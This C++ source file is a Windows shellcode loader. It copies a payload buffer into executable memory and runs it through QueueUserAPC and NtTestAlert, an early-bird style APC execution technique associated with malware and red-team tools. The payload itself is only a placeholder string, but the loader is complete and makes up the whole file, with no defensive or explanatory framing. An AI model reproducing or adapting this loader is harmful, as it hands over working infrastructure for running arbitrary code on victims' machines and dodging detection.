#include <windows.h>
#include <iostream>
#include <vector>
#include <memory>



class InjectionHandlerError : public std::exception {
private:
	std::string text;
public: 
	InjectionHandlerError(const std::string& textt) : text(textt) {}
	const char* what() const noexcept override {
		return text.c_str();
	}
};

using NtTestAlertFunction = NTSTATUS(NTAPI*)(); // DEFINING NTTEST ALERT TO FUNCTION POINTER

class Payload {
private: 
	static constexpr unsigned char data[] = 
		"Add your code here"

public:
	static constexpr size_t size = sizeof(data) - 1;
	static const unsigned char* getData() {
		return data;
	}
};
// can get through payload::data payload::size
class InjectPayload {
private:
	LPVOID payloadMemory;
	HANDLE currentProcess;
	HANDLE currentThread;

	NtTestAlertFunction NtTestAlert;

	void resolveapis() {
		NtTestAlert = (NtTestAlertFunction)(GetProcAddress(GetModuleHandleA("ntdll"), "NtTestAlert"));
	};

	void AllocateMemory() {
		payloadMemory =
			VirtualAlloc(nullptr,
				Payload::size,
				MEM_COMMIT | MEM_RESERVE,
				PAGE_EXECUTE_READWRITE
			);

		if (!payloadMemory) {
			throw InjectionHandlerError("Failed to allocate memory");
			}


	}

	void WriteMemory() {

		if (!WriteProcessMemory(
			GetCurrentProcess(),
			payloadMemory,
			(void*)Payload::getData(),
			Payload::size,
			NULL)
			) {
			throw InjectionHandlerError("Failed to write memory, sorry buddy");
		}
	}


	void QueueApc() {
		PTHREAD_START_ROUTINE apcRoutine = (PTHREAD_START_ROUTINE)payloadMemory;

		QueueUserAPC((PAPCFUNC)apcRoutine, GetCurrentThread(), NULL);
	}


public:
	InjectPayload() {
		currentProcess = GetCurrentProcess();
		currentThread = GetCurrentThread();
	}


	void Inject() {
		std::cout << "Been called in inject function" << std::endl;
		try {
	
			resolveapis();
			AllocateMemory();
			WriteMemory();
			QueueApc();

			NTSTATUS status = NtTestAlert();
			std::cout << "Status: " << status << '\n';
			if (status != 0) {
				throw InjectionHandlerError("NtTestAlert Didn't work");
			};

		}
		catch (const InjectionHandlerError& e) {
			std::cout << "Error" << e.what() << std::endl;
			cleanup();
			throw;
		};
	};

	void cleanup() { //deallocating the memory incase it fucks up
		if (payloadMemory) {
			VirtualFree(payloadMemory, 0, MEM_RELEASE);
			payloadMemory = nullptr;
		}
	}

	~InjectPayload() {
		cleanup();
	}
};


int main() {
	std::cout << "Attempt to inject" << std::endl;
	InjectPayload inject;

	inject.Inject();



	
	return 0;
}
